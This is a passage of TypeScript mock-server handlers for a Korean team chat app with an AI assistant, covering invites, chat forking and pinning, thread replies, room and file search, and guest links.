        this.note(i!.leadBy, { kind: 'lead_joined', inviteId: i!.id, leadFor: i!.leadFor, joinerId: u.id, joinedAt: at })
        this.publish({ type: 'notice', data: { level: 'info', code: 'owner_lead_joined', message: `${i!.leadFor}에게 보낸 팀장 링크로 ${u.name}님이 들어왔어요` } })
      }
      return { status: 201, cookie: this.startSession(u), body: { me: this.me(u, '') } }
    },
    // Join with Google from an invite: the token in the body, an accept's checks, then Google (guests: a password)
    startGoogleInvite: (c) => {
      const i = this.invites.find((x) => x.token === c.body.token && !x.usedAt)
      if (!i) fail('gone', 410)
      if (i!.role === 'guest') fail('forbidden', 403, serverMsg('googleGuestJoin', this.localeOf(c.req)), undefined, { reason: 'guest_password_only' })
      const username = c.body.username
      if (username && this.users.some((u) => u.username.toLowerCase() === username.toLowerCase())) fail('conflict', 409, '이미 쓰고 있는 아이디예요.', { 'body.username': 'taken' })
      return this.googleStart(c.req, 'join', null, '/invite', { kind: 'invite', token: c.body.token, username: username ?? null, name: c.body.name ?? null, locale: c.body.locale ?? null })
    },

    listChats: (c) => {
      const q = (c.query.q ?? '').toLowerCase()
      const trash = c.query.trash === '1' || c.query.trash === 'true'
      let list = this.chats.filter((x) => !!x.deletedAt === trash)
      if (c.query.projectId) list = list.filter((x) => x.projectId === c.query.projectId)
      if (c.query.sideRoomId) list = list.filter((x) => x.sideRoomId === c.query.sideRoomId)
      if (q) list = list.filter((x) => x.title.toLowerCase().includes(q) || this.messages.some((m) => m.chatId === x.id && m.content.toLowerCase().includes(q)))
      // ids: only these chats of my list (the originals of continuations no page brought), pins not first
      if (c.query.ids) { const ids = String(c.query.ids).split(','); return { items: list.filter((x) => ids.includes(x.id)).sort((a, b) => (a.updatedAt < b.updatedAt ? 1 : -1)), nextCursor: null } }
      const newest = [...list].sort((a, b) => (a.updatedAt < b.updatedAt ? 1 : -1))
      // pinned chats first (server/src/routes/chats.ts listChats), not in a search or the trash
      if (q || trash) return { items: newest, nextCursor: null }
      const pins = newest.filter((x) => x.pinnedAt).sort((a, b) => b.pinnedAt!.localeCompare(a.pinnedAt!))
      return { items: [...pins, ...newest.filter((x) => !x.pinnedAt)], nextCursor: null }
    },
    chatEngines: (c) => {
      const e = this.enginesResponse()
      const canChoose = this.canChoose(c.user)
      return {
        canChoose, defaultEngine: this.settings.defaultEngine, defaultModel: this.settings.defaultModel, defaultEffort: this.settings.defaultEffort ?? null,
        // like the server: Claude Code and Codex take a depth (빠르게 · 보통 · 꼼꼼하게), the API engine none
        // (the levels per engine: docs/decisions/20261208-engine-picker-t3-style.md)
        engines: canChoose ? e.engines.filter((x) => x.enabled).map((x) => ({ id: x.id, label: x.label, models: x.models, effort: x.id !== 'api', ...(x.id !== 'api' ? { efforts: ['quick', 'normal', 'thorough'] as Effort[] } : {}) })) : [],
      }
    },
    createChat: (c) => {
      this.guardEngine('createChat', c.user, c.body, { engine: this.settings.defaultEngine, model: this.settings.defaultModel })
      const chat: Chat = { id: uuidv7(), projectId: c.body.projectId ?? null, title: c.body.title ?? '', engine: c.body.engine ?? 'claude-code', model: c.body.model ?? null, ...(c.body.effort ? { effort: c.body.effort } : {}), createdAt: now(), updatedAt: now(), deletedAt: null, runState: 'idle', ...(c.body.sideRoomId ? { sideRoomId: c.body.sideRoomId } : {}) }
      this.chats.push(chat)
      return { status: 201, body: chat }
    },
    // "Continue in a chat only you see" (server chat/fork.ts): a new chat of mine, in the shared chat's project (one shared
    // with people: outside projects), with its finished messages as I see them; the original is not changed
    forkChat: (c) => {
      const src = this.chats.find((y) => y.id === c.params.id && !y.deletedAt) ?? fail('not_found', 404)
      // a shared chat: in its project (one shared with people: outside projects); my own chat ("Fork"): in its own
      // project; someone else's private chat: 404
      const shared = this.sharedChats.has(src.id) || this.peopleShared.has(src.id)
      if (!shared && (this.chatOwners.get(src.id) ?? c.user.id) !== c.user.id) fail('not_found', 404)
      if (src.sideRoomId || src.schedule) fail('conflict', 409, '이 채팅은 나만 보는 채팅으로 이어 할 수 없어요.', undefined, { reason: 'fork_not_here' })
      // (a chat shared with people forks outside projects: its shared layer's projectId is not a project's)
      const proj = this.peopleShared.has(src.id) ? null : shared ? this.sharedChats.get(src.id)?.projectId : src.projectId
      const shown = this.path(src.id)
      const cut = shown.findIndex((m) => m.status === 'streaming')
      const msgs = cut < 0 ? shown : shown.slice(0, cut)
      while (msgs.length && msgs[msgs.length - 1]!.role === 'user') msgs.pop()
      if (!msgs.some((m) => m.role === 'assistant')) fail('conflict', 409, '아직 이어 갈 내용이 없어요. 답이 끝나면 다시 해 주세요.', undefined, { reason: 'fork_nothing' })
      // under the chat it came from in my history (Chat.forkParents: mine, and the first one that is not)
      const parents = [src.id, ...(shared ? [] : src.forkParents ?? [])].slice(0, 8)
      // "<title> (이어서)" (once), the line back with the original's title
      const title = !src.title || src.title.endsWith(' (이어서)') ? src.title : `${src.title} (이어서)`
      const chat: Chat = { id: uuidv7(), projectId: proj ?? null, title, engine: src.engine, model: src.model, createdAt: now(), updatedAt: now(), deletedAt: null, runState: 'idle', forkedFrom: { title: src.title, chatId: src.id }, forkParents: parents }
      this.chats.push(chat)
      this.chatOwners.set(chat.id, c.user.id)
      const ids = new Map<string, string>()
      for (const m of msgs) {
        const copy = this.message({ ...m, id: uuidv7(), chatId: chat.id, parentId: m.parentId ? ids.get(m.parentId) ?? null : null, branch: { index: 0, count: 1, siblingIds: [] } })
        ids.set(m.id, copy.id)
      }
      this.activeLeaf.set(chat.id, ids.get(msgs[msgs.length - 1]!.id)!)
      this.forkUnnamed.add(chat.id)
      return { status: 201, body: chat }
    },
    getChat: (c) => {
      const x = this.chats.find((y) => y.id === c.params.id) ?? fail('not_found', 404)
      // a shared chat of a project in the trash: 404, with why for its members (chat/shared.ts chatFor; QA TC-1060)
      const s = this.sharedChats.get(x.id)
      const tp = s && this.projects.find((y) => y.id === s.projectId)
      if (tp?.inTrash) fail('not_found', 404, undefined, undefined, this.projectWasMember(tp, c.user) ? { reason: 'project_in_trash', projectId: tp.id } : undefined)
      // a shared chat of a project the caller was taken out of: 404 with the project's name (QA TC-1067)
      const pr = x.projectId ? this.projects.find((p) => p.id === x.projectId) : undefined
      if (pr && !x.deletedAt && this.sharedChats.has(x.id) && this.formerMembers.has(`${pr.id}:${c.user.id}`) && !this.projectSees(pr, c.user)) this.notFoundFor(pr.id, c.user.id)
      return x
    },
    getChatQueue: (c) => {
      const assistant = this.messages.find(m => m.chatId === c.params.id && m.status === 'streaming')
      const position = assistant ? this.queuePositions.get(c.params.id!) ?? 0 : null
      return { state: position === null ? 'idle' : position > 0 ? 'queued' : 'running',
        turnId: assistant?.turnId ?? null, messageId: assistant?.id ?? null, position, epoch: this.epoch, revision: this.queueRevision }
    },
    updateChat: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      this.guardEngine('updateChat', c.user, c.body, chat)
      // "Detach to top level" (routes/chats.ts): the fork stands at the top of my history; its last activity stays
      const { forkParent, ...rest } = c.body
      if (forkParent === null) delete chat.forkParents
      // the person's own name is never replaced (server chat/title.ts)
      if (rest.title !== undefined) this.forkUnnamed.delete(chat.id)
      Object.assign(chat, Object.fromEntries(Object.entries(rest).filter(([, v]) => v !== undefined)))
      return chat
    },
    deleteChat: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      chat.deletedAt = now()
      delete chat.pinnedAt
      return { id: chat.id, deletedAt: chat.deletedAt, purgeAt: new Date(Date.now() + 7 * 86400_000).toISOString() }
    },
    // "상단에 고정" / "고정 해제" (server/src/chat/pins.ts). The mock keeps one pin per chat, on the chat itself (the
    // server's are each person's own, tests/unit/b-chat-pins.test.ts)
    pinChat: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id && !x.deletedAt) ?? fail('not_found', 404)
      if (!chat.pinnedAt) {
        chat.pinnedAt = now()
        this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
      }
      return chat
    },
    unpinChat: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id && !x.deletedAt) ?? fail('not_found', 404)
      if (chat.pinnedAt) {
        delete chat.pinnedAt
        this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
      }
      return chat
    },
    markChatSeen: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (chat.unseen) {
        delete chat.unseen
        this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
      }
      return chat
    },
    restoreChat: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      chat.deletedAt = null
      return chat
    },
    listMessages: (c) => ({ items: this.path(c.params.id!).map((m) => {
      const th = m.role === 'assistant' ? this.threadSummary(m.id, c.user.id) : null
      const cs = m.role === 'assistant' ? this.commentSummary(c.params.id!, m.id, c.user.id) : undefined
      // sent to its project's room, where its comments are that room's thread: the room for the comment panel's chip
      const link = m.role === 'assistant' ? this.answerRoomLinks.get(m.id) : undefined
      const live = link?.comments && (this.roomMessages.get(link.roomId) ?? []).find((x) => x.id === link.rootId && !x.deletedAt)
      const room = live ? this.rooms.find((r) => r.id === link!.roomId) : undefined
      const rth = live ? { roomId: link!.roomId, rootId: link!.rootId, name: room?.name ?? '' } : null
      return th || cs || rth ? { ...m, ...(th ? { thread: th } : {}), ...(cs ? { comments: cs } : {}), ...(rth ? { roomThread: rth } : {}) } : m
    }), nextCursor: null }),
    readComments: (c) => {
      this.commentReads.set(`${c.params.id}/${c.user.id}/${c.body.answerId ?? ''}`, now())
      return { ok: true as const }
    },
    listChatThread: (c) => {
      const { chat, m } = this.threadRoot(c.params.id!, c.params.messageId!)
      const view = this.view(m)
      const th = this.threadSummary(m.id, c.user.id)
      const replies = this.chatThreadReplies.filter((r) => r.rootId === m.id)
      const shown = this.path(chat.id).some((x) => x.id === m.id)
      return { root: th ? { ...view, thread: th } : view, replies: replies.slice(-50).map((r) => this.threadReplyOut(r, c.user.id)), nextCursor: null, canReply: !this.allConfidential && replies.length < 500, ...(this.allConfidential ? { readOnlyReason: 'safe_ops' } : {}), version: { index: view.branch.index + 1, count: view.branch.count }, onShownBranch: shown, full: replies.length >= 500, ...(!this.allConfidential ? { people: this.threadPeople(c.user.id) } : {}) }
    },
    sendChatThreadReply: (c) => {
      const { m } = this.threadRoot(c.params.id!, c.params.messageId!)
      if (this.allConfidential) fail('conflict', 409, '이 팀의 보안 설정 때문에 공유 채팅을 이어갈 수 없어요.', undefined, { reason: 'safe_ops' })
      const again = this.chatThreadReplies.find((r) => r.authorId === c.user.id && r.clientId === c.body.clientId)
      if (again) return { status: 201, body: this.threadReplyOut(again, c.user.id) }
      // the server keeps only mentions of people who see the thread (threadPeople)
      const allowed = new Set(this.threadPeople(c.user.id).map((u) => u.id))
      const mentions = [...new Set((c.body.mentions ?? []) as string[])].filter((id) => allowed.has(id))
      const r = { id: uuidv7(), chatId: c.params.id!, rootId: m.id, authorId: c.user.id, content: String(c.body.text).trimEnd(), clientId: String(c.body.clientId), createdAt: now(), mentions }
      this.chatThreadReplies.push(r)
      const follows = this.chatThreadFollows.get(m.id) ?? new Map<string, string | null>()
      this.chatThreadFollows.set(m.id, follows)
      const asker = this.messages.find((x) => x.id === m.parentId)?.author?.id
      if (asker && !follows.has(asker)) follows.set(asker, null)
      follows.set(c.user.id, r.id)
      // (every window of the mock hears it; the summary as its sender sees it, nothing new for them)
      this.publish({ type: 'chat.thread', data: { chatId: r.chatId, rootId: m.id, change: 'reply', reply: { ...this.threadReplyOut(r, c.user.id), canDelete: false }, thread: { ...this.threadSummary(m.id, c.user.id)!, newReplies: false } } })
      return { status: 201, body: this.threadReplyOut(r, c.user.id) }
    },
    deleteChatThreadReply: (c) => {
      const r = this.chatThreadReplies.find((x) => x.id === c.params.replyId && x.chatId === c.params.id) ?? fail('not_found', 404)
      const chat = this.chats.find((x) => x.id === r.chatId)
      if (r.authorId !== c.user.id && chat?.shared?.by.id !== c.user.id) fail('forbidden', 403)
      this.chatThreadReplies = this.chatThreadReplies.filter((x) => x.id !== r.id)
      this.publish({ type: 'chat.thread', data: { chatId: r.chatId, rootId: r.rootId, change: 'deleted', replyId: r.id, thread: this.threadSummary(r.rootId, c.user.id) } })
      return undefined
    },
    listPeopleMessages: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const all = this.peopleMsgs.filter((p) => p.chatId === chat.id)
      // newest page first, oldest first within it; the cursor: the oldest id of the page before
      const before = c.query.cursor ? all.filter((p) => p.id < String(c.query.cursor)) : all
      const page = before.slice(-50)
      return { items: page.map((p) => this.peopleOut(p, c.user.id)), nextCursor: before.length > page.length ? page[0]!.id : null }
    },
    sendPeopleMessage: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (!this.sharerOf(chat.id)) fail('conflict', 409, '여러 사람이 보는 채팅에서만 보낼 수 있어요.', undefined, { reason: 'people_messages_shared_only' })
      if (this.allConfidential) fail('conflict', 409, '이 팀의 보안 설정 때문에 공유 채팅을 이어갈 수 없어요.', undefined, { reason: 'safe_ops' })
      const again = this.peopleMsgs.find((p) => p.authorId === c.user.id && p.clientId === c.body.clientId)
      if (again) return { status: 201, body: this.peopleOut(again, c.user.id) }
      const replyTo = c.body.replyTo as { kind: 'message' | 'people'; id: string } | undefined
      if (replyTo && !this.quoteOf(chat.id, replyTo)) fail('not_found', 404)
      const allowed = new Set(this.mentionPeople(c.user.id, chat.id).map((u) => u.id))
      const mentions = [...new Set((c.body.mentions ?? []) as string[])].filter((id) => allowed.has(id))
      // its photos and files: the sender's uploads of this chat (server: the same steps as a message to Trina there)
      const attachments = ((c.body.attachmentIds ?? []) as string[]).map((id) => this.attachments.get(id)).filter(Boolean).map((a) => { const { data: _d, ...rest } = a!; return rest as Attachment })
      if (attachments.length !== new Set((c.body.attachmentIds ?? []) as string[]).size) fail('validation', 400, '첨부 파일을 찾을 수 없어요. 다시 올려 주세요.')
      const answerId = (c.body.answerId ?? null) as string | null
      if (answerId && !this.messages.some((m) => m.id === answerId && m.chatId === chat.id && m.role === 'assistant')) fail('not_found', 404)
      // "@전체" (server people-messages.ts mentionAllOf; the mock has no team-wide rule): the word in the text, everyone told
      const all = c.body.mentionsAll === true
      if (all && !roomMentionAllIn(String(c.body.content ?? ''))) fail('validation', 400)
      const p = { id: uuidv7(), chatId: chat.id, authorId: c.user.id, content: String(c.body.content ?? ''), mentions, ...(replyTo ? { replyTo } : {}), clientId: String(c.body.clientId), createdAt: now(), editedAt: null, ...(attachments.length ? { attachments } : {}), answerId, ...(all ? { mentionsAll: true as const } : {}) }
      this.peopleMsgs.push(p)
      this.publish({ type: 'chat.people', data: { chatId: chat.id, change: 'created', message: { ...this.peopleOut(p, '-'), canEdit: false, canDelete: false } } })
      // each person it mentions: a mention row in their Inbox, told at once (server/src/chat/message-notices.ts note)
      for (const uid of all ? [...new Set([...mentions, ...allowed])] : mentions) this.note(uid, { kind: 'chat_mention', chatId: chat.id, peopleId: p.id, byId: c.user.id })
      return { status: 201, body: this.peopleOut(p, c.user.id) }
    },
    editPeopleMessage: (c) => {
      const p = this.peopleMsgs.find((x) => x.id === c.params.messageId && x.chatId === c.params.id) ?? fail('not_found', 404)
      if (p.authorId !== c.user.id) fail('forbidden', 403, undefined, undefined, { reason: 'people_message_not_yours' })
      if (p.deleted) fail('conflict', 409)
      p.content = String(c.body.content)
      if (c.body.mentions) p.mentions = c.body.mentions as string[]
      p.editedAt = now()
      this.publish({ type: 'chat.people', data: { chatId: p.chatId, change: 'edited', message: { ...this.peopleOut(p, '-'), canEdit: false, canDelete: false } } })
      return this.peopleOut(p, c.user.id)
    },
    deletePeopleMessage: (c) => {
      const p = this.peopleMsgs.find((x) => x.id === c.params.messageId && x.chatId === c.params.id) ?? fail('not_found', 404)
      if (p.authorId !== c.user.id && this.sharerOf(p.chatId) !== c.user.id) fail('forbidden', 403)
      p.deleted = true
      p.content = ''
      p.mentions = []
      delete p.replyTo
      delete p.attachments
      this.publish({ type: 'chat.people', data: { chatId: p.chatId, change: 'deleted', message: this.peopleOut(p, '-') } })
      return this.peopleOut(p, c.user.id)
    },
    chatWatchers: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (!this.sharerOf(chat.id) && !chat.shared) return { people: [] }
      const ids = new Set(this.chatWatcherIds.get(chat.id) ?? [])
      return { people: this.mentionPeople(c.user.id, chat.id).filter((u) => ids.has(u.id)) }
    },
    chatMentionPeople: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const people = this.sharerOf(chat.id) ? this.mentionPeople(c.user.id, chat.id) : []
      // "@전체": how many it tells (2+; the mock hides no answer, so answerId changes nothing)
      return { people, ...(people.length >= 2 ? { everyone: people.length } : {}) }
    },
    setChatNotifyLevel: async (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (!this.sharerOf(chat.id)) fail('bad_request', 400, undefined, undefined, { reason: 'chat_mute_people_only' })
      const key = `${c.user.id}:${chat.id}`
      if (c.body.level) this.notifyLevels.set(key, c.body.level)
      else this.notifyLevels.delete(key)
      const level = this.notifyLevels.get(key) ?? (chat.projectId ? 'mentions' : 'all')
      // the chat as this person sees it (its shared layer's view), with the level
      const seen = (await this.handlers.getChat!({ ...c, params: { id: chat.id } })) as Chat
      return { ...seen, notifyLevel: level, notifyLevelSource: this.notifyLevels.has(key) ? ('own' as const) : ('kind_default' as const), muted: level === 'off' ? (true as const) : undefined }
    },
    markChatThreadRead: (c) => {
      const { m } = this.threadRoot(c.params.id!, c.params.messageId!)
      if (!this.chatThreadReplies.some((r) => r.id === c.body.upTo && r.rootId === m.id)) fail('not_found', 404)
      const follows = this.chatThreadFollows.get(m.id)
      if (follows?.has(c.user.id) && (follows.get(c.user.id) ?? '') < c.body.upTo) follows.set(c.user.id, c.body.upTo)
      return undefined
    },
    messageSources: (c) => {
      const m = this.messages.find((x) => x.id === c.params.messageId && x.chatId === c.params.id) ?? fail('not_found', 404)
      const files: MessageSourceFile[] = []
      let unavailable = 0
      for (const f of this.sources.get(m.id) ?? []) {
        if (this.files.get(f.path)?.type === 'file' && this.access(f.path, c.user) !== 'none') files.push(f)
        else unavailable++
      }
      return { files, unavailable }
    },
    // "대화방에 보내기": like server/src/chat/answer-share.ts, short. The press sends it; links stay links
    shareAnswerToRoom: (c) => {
      const m = this.messages.find((x) => x.id === c.params.messageId && x.chatId === c.params.id && x.role === 'assistant') ?? fail('not_found', 404)
      const room = this.rooms.find((r) => r.id === c.body.roomId) ?? fail('not_found', 404)
      if (m.status !== 'done' || !m.content.trim()) fail('conflict', 409, '끝난 답변만 대화에 보낼 수 있어요. 답변이 끝난 뒤 다시 보내 주세요.')
      const list = this.roomMessages.get(room.id) ?? []
      const again = this.sharedByClientId.get(c.body.clientMessageId)
      if (again) return { status: 'sent', message: again, cut: !!again.sharedAnswer?.cut }
      const { body, at, cut } = answerShareBody(c.body.note, m.content, '…(이하 생략) 전체는 내 트리나 채팅에서')
      // the team files it links to that I may open (a viewer's own check, like an AI answer in a room)
      const linked = [...body.matchAll(/[?&]path=([^&)\s#]+)/g)].map((x) => decodeURIComponent(x[1]!))
      const openable = [...new Set(linked)].filter((p) => this.files.get(p)?.type === 'file' && this.access(p, c.user) !== 'none')
      const files: RoomFile[] = []
      const seq = Math.max(room.lastSeq, 0, ...list.map((x) => x.seq)) + 1
      // a shared chat's answer in a project's room: its thread is the answer's comments (server answer-room-threads.ts
      // commentLinks; the mock does not check that the room is the chat's own project's)
      const comments = !c.body.threadRootId && !!this.sharerOf(m.chatId) && !!(room as { project?: { room?: boolean } }).project?.room
      const message = RoomMessage.parse({
        id: uuidv7(), roomId: room.id, seq, authorKind: 'user', author: { id: c.user.id, name: c.user.name }, askedBy: null, visibility: 'room', body, replyTo: null,
        mentions: [], files, createdAt: now(), editedAt: null, deletedAt: null, sharedAnswer: { at, cut }, openable,
        ...(c.body.threadRootId ? { threadRootId: c.body.threadRootId } : { sharedFrom: { chatId: m.chatId, messageId: m.id, ...(comments ? { comments: 'write' } : {}) } }),
        ...(comments ? { answerComments: true } : {}),
      })
      // a message of the timeline starts a thread there: the chat's line under the answer (server answer-room-threads.ts)
      if (!c.body.threadRootId) this.answerRoomLinks.set(m.id, { roomId: room.id, rootId: message.id, comments })
      list.push(message)
      this.roomMessages.set(room.id, list)
      this.sharedByClientId.set(c.body.clientMessageId, message)
      Object.assign(room, { lastSeq: seq, lastReadSeq: seq, activityAt: message.createdAt, lastMessage: { id: message.id, seq, author: message.author, excerpt: body.slice(0, 120), fileCount: files.length, deleted: false, createdAt: message.createdAt } })
      this.publish({ type: 'room.message', data: { roomId: room.id, message } })
      return { status: 'sent', message, cut }
    },
    // the rooms' own reads: what was sent here, the room's people, no AI at work
    getRoom: (c) => ((r) => (c.user.role === 'guest' ? { ...r, canRename: false } : r))(this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)),
    listRoomMessages: (c) => {
      const room = this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)
      // an answer card whose thread is its answer's comments: their summary as its thread line
      const items = (this.roomMessages.get(room.id) ?? []).map((m) => {
        if (!m.answerComments || !m.sharedFrom?.comments) return m
        const cs = this.commentSummary(m.sharedFrom.chatId, m.sharedFrom.messageId, c.user.id)
        const last = [...this.peopleMsgs].reverse().find((p) => p.chatId === m.sharedFrom!.chatId && p.answerId === m.sharedFrom!.messageId && !p.deleted)
        return cs ? { ...m, thread: { replyCount: cs.count, lastReplyAt: last?.createdAt ?? null, repliers: cs.people, newReplies: cs.unread > 0 } } : m
      })
      return { items, nextCursor: null }
    },
    // ⌘K: the messages of the rooms here that hold the text (one page, newest first), like the server's
    searchRoomMessages: (c) => {
      const q = String(c.query.q ?? '').trim().toLowerCase()
      const items = this.rooms.flatMap((room) => (this.roomMessages.get(room.id) ?? []).filter((m) => !m.deletedAt && !m.event && m.body.toLowerCase().includes(q)).map((m) => ({ m, room })))
        .sort((a, b) => b.m.createdAt.localeCompare(a.m.createdAt)).slice(0, Number(c.query.limit ?? 20))
      const rooms = [...new Set(items.map((x) => x.room))].map((r) => ({ id: r.id, kind: r.kind, name: r.name, peers: r.peers, memberCount: r.memberCount }))
      return {
        items: items.map(({ m }) => ({ id: m.id, roomId: m.roomId, threadRootId: m.threadRootId ?? null, authorKind: m.authorKind, author: m.authorKind === 'ai' ? null : m.author, askedBy: m.authorKind === 'ai' ? m.askedBy : null, markdown: m.authorKind === 'ai' || !!m.sharedAnswer, snippet: m.body.slice(0, 200), createdAt: m.createdAt })),
        rooms, nextCursor: null,
      }
    },
    // and the files sent with them, by name (every word), newest first, like the server's
    // like server/src/rooms/search.ts listMyRoomFiles: my own files of messages not deleted, largest first
    listMyRoomFiles: (c) => {
      const items = this.rooms.flatMap((room) => (this.roomMessages.get(room.id) ?? []).filter((m) => !m.deletedAt && !m.event && m.authorKind !== 'ai' && m.author?.id === c.user.id).flatMap((m) => m.files.map((file) => ({ m, room, file }))))
        .sort((a, b) => b.file.size - a.file.size)
      const rooms = [...new Set(items.map((x) => x.room))].map((r) => ({ id: r.id, kind: r.kind, name: r.name, peers: r.peers, memberCount: r.memberCount }))
      return { items: items.map(({ m, file }) => ({ file, messageId: m.id, roomId: m.roomId, threadRootId: m.threadRootId ?? null, author: m.author, createdAt: m.createdAt })), rooms, nextCursor: null, totalBytes: items.reduce((n, x) => n + x.file.size, 0) }
    },
    searchRoomFiles: (c) => {
      const words = String(c.query.q ?? '').trim().toLowerCase().split(/\s+/).filter(Boolean)
      const items = this.rooms.flatMap((room) => (this.roomMessages.get(room.id) ?? []).filter((m) => !m.deletedAt && !m.event).flatMap((m) => m.files.filter((f) => words.every((w) => f.name.toLowerCase().includes(w))).map((file) => ({ m, room, file }))))
        .sort((a, b) => b.m.createdAt.localeCompare(a.m.createdAt)).slice(0, Number(c.query.limit ?? 20))
      const rooms = [...new Set(items.map((x) => x.room))].map((r) => ({ id: r.id, kind: r.kind, name: r.name, peers: r.peers, memberCount: r.memberCount }))
      return { items: items.map(({ m, file }) => ({ file, messageId: m.id, roomId: m.roomId, threadRootId: m.threadRootId ?? null, author: m.authorKind === 'ai' ? null : m.author, createdAt: m.createdAt })), rooms, nextCursor: null }
    },
    // like server/src/rooms/search.ts listRoomFiles: one room's files, newest first, in pages of `limit` (the cursor is
    // the next one's place); a project's chat room has none (404)
    listRoomFiles: (c) => {
      const room = this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)
      if (this.projectOfRoom(room.id)) fail('not_found', 404)
      const all = (this.roomMessages.get(room.id) ?? []).filter((m) => !m.deletedAt && !m.event && m.visibility === 'room').flatMap((m) => m.files.filter((f) => !f.state).map((file) => ({ m, file })))
        .sort((a, b) => b.m.createdAt.localeCompare(a.m.createdAt) || b.m.seq - a.m.seq)
      const at = Number(c.query.cursor ?? 0) || 0
      const limit = Number(c.query.limit ?? 20)
      const page = all.slice(at, at + limit)
      return { items: page.map(({ m, file }) => ({ file, messageId: m.id, roomId: m.roomId, threadRootId: m.threadRootId ?? null, author: m.authorKind === 'ai' ? null : m.author, createdAt: m.createdAt })), nextCursor: at + limit < all.length ? String(at + limit) : null }
    },
    // like server/src/rooms/search.ts recentRoomFiles: the newest five of all my rooms
    recentRoomFiles: (c) => {
      const items = this.rooms.filter((room) => this.projectRoomFor(room, c.user)).flatMap((room) => (this.roomMessages.get(room.id) ?? []).filter((m) => !m.deletedAt && !m.event && m.visibility === 'room').flatMap((m) => m.files.filter((f) => !f.state).map((file) => ({ m, room, file }))))
        .sort((a, b) => b.m.createdAt.localeCompare(a.m.createdAt) || b.m.seq - a.m.seq).slice(0, 5)
      const rooms = [...new Set(items.map((x) => x.room))].map((r) => ({ id: r.id, kind: r.kind, name: r.name, peers: r.peers, memberCount: r.memberCount }))
      return { items: items.map(({ m, file }) => ({ file, messageId: m.id, roomId: m.roomId, threadRootId: m.threadRootId ?? null, author: m.authorKind === 'ai' ? null : m.author, createdAt: m.createdAt })), rooms }
    },
    // like server/src/auth/accounts.ts createGuestInvite (short): a member of the group chat (the rooms of POST /__test/rooms
    // are the caller's), or a project's creator, the owner or an admin; team AI only from the owner or an admin; the cap
    createGuestInvite: (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      const place = c.body.place as { kind: 'room' | 'project'; id: string }
      const staff = c.user.role === 'owner' || c.user.role === 'admin'
      if (place.kind === 'room' && !this.rooms.some((r) => r.id === place.id && r.kind === 'group')) fail('forbidden', 403)
      if (place.kind === 'project') {
        const pr = this.projects.find((x) => x.id === place.id && !x.inTrash) ?? fail('not_found', 404)
        // a personal project is no guest place until shared (server/src/auth/guest-invites.ts inviteMakerOk)
        if (pr.folderPath.startsWith('users/')) fail('forbidden', 403)
        if (!staff && pr.createdBy?.id !== c.user.id) fail('forbidden', 403)
      }
      if (c.body.ai.mode === 'team' && !staff) fail('forbidden', 403)
      this.assertGuestLinkFree()
      const token = 'inv' + uuidv7().replace(/-/g, '')
      const i = { id: uuidv7(), role: 'guest' as const, groupIds: [] as string[], createdBy: { id: c.user.id, name: c.user.name }, createdAt: now(), expiresAt: new Date(Date.now() + (c.body.expiresInHours ?? 168) * 3600_000).toISOString(), usedAt: null, usedBy: null, leadFor: null, guestPlace: place, guestAi: c.body.ai as GuestAiChoice, ...(c.body.name ? { guestName: c.body.name as string } : {}), token }
      this.invites.push(i)
      const { token: _t, guestAi: _a, ...invite } = i as typeof i & { guestName?: string }
      return { status: 201, body: { invite, token, url: `/invite/${token}` } }
    },
    // like server/src/auth/guest-invites.ts listGuestLinks / cancelGuestLink / renewGuestLink (short): the open guest links
    // into a place, a member's own or every one for the owner and admins; cancel or renew by the maker or staff
    listGuestLinks: (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      const staff = c.user.role === 'owner' || c.user.role === 'admin'
      const open = this.invites.filter((i) => i.role === 'guest' && !i.usedAt && Date.parse(i.expiresAt) > Date.now() && (i as { guestPlace?: { kind: string; id: string } }).guestPlace?.kind === c.query.kind && (i as { guestPlace?: { kind: string; id: string } }).guestPlace?.id === c.query.id && (staff || i.createdBy?.id === c.user.id))
      return { items: open.map((i) => ({ id: i.id, ...((i as { guestName?: string }).guestName ? { guestName: (i as { guestName?: string }).guestName } : {}), createdBy: i.createdBy, createdAt: i.createdAt, expiresAt: i.expiresAt, mine: i.createdBy?.id === c.user.id, ai: ((i as { guestAi?: GuestAiChoice }).guestAi?.mode ?? 'none') as 'none' | 'own' | 'team' })) }
    },
    cancelGuestLink: (c) => {
      const staff = c.user.role === 'owner' || c.user.role === 'admin'
      const i = this.invites.find((x) => x.id === c.params.id && x.role === 'guest' && !x.usedAt && (staff || x.createdBy?.id === c.user.id)) ?? fail('not_found', 404)
      this.invites = this.invites.filter((x) => x !== i)
      return undefined
    },
    renewGuestLink: (c) => {
      const staff = c.user.role === 'owner' || c.user.role === 'admin'
      const old = this.invites.find((x) => x.id === c.params.id && x.role === 'guest' && !x.usedAt && (staff || x.createdBy?.id === c.user.id)) ?? fail('not_found', 404)
      this.invites = this.invites.filter((x) => x !== old)
      const token = 'inv' + uuidv7().replace(/-/g, '')
      const i = { ...old, id: uuidv7(), createdBy: { id: c.user.id, name: c.user.name }, createdAt: now(), expiresAt: new Date(Date.now() + 168 * 3600_000).toISOString(), token }
      this.invites.push(i)
      const { token: _t, guestAi: _a, ...invite } = i as typeof i & { guestAi?: unknown }
      return { status: 201, body: { invite, token, url: `/invite/${token}` } }
    },
    // like server/src/auth/accounts.ts guestInviteLimit: the guest cap now; seats and the plan page for the owner and admins
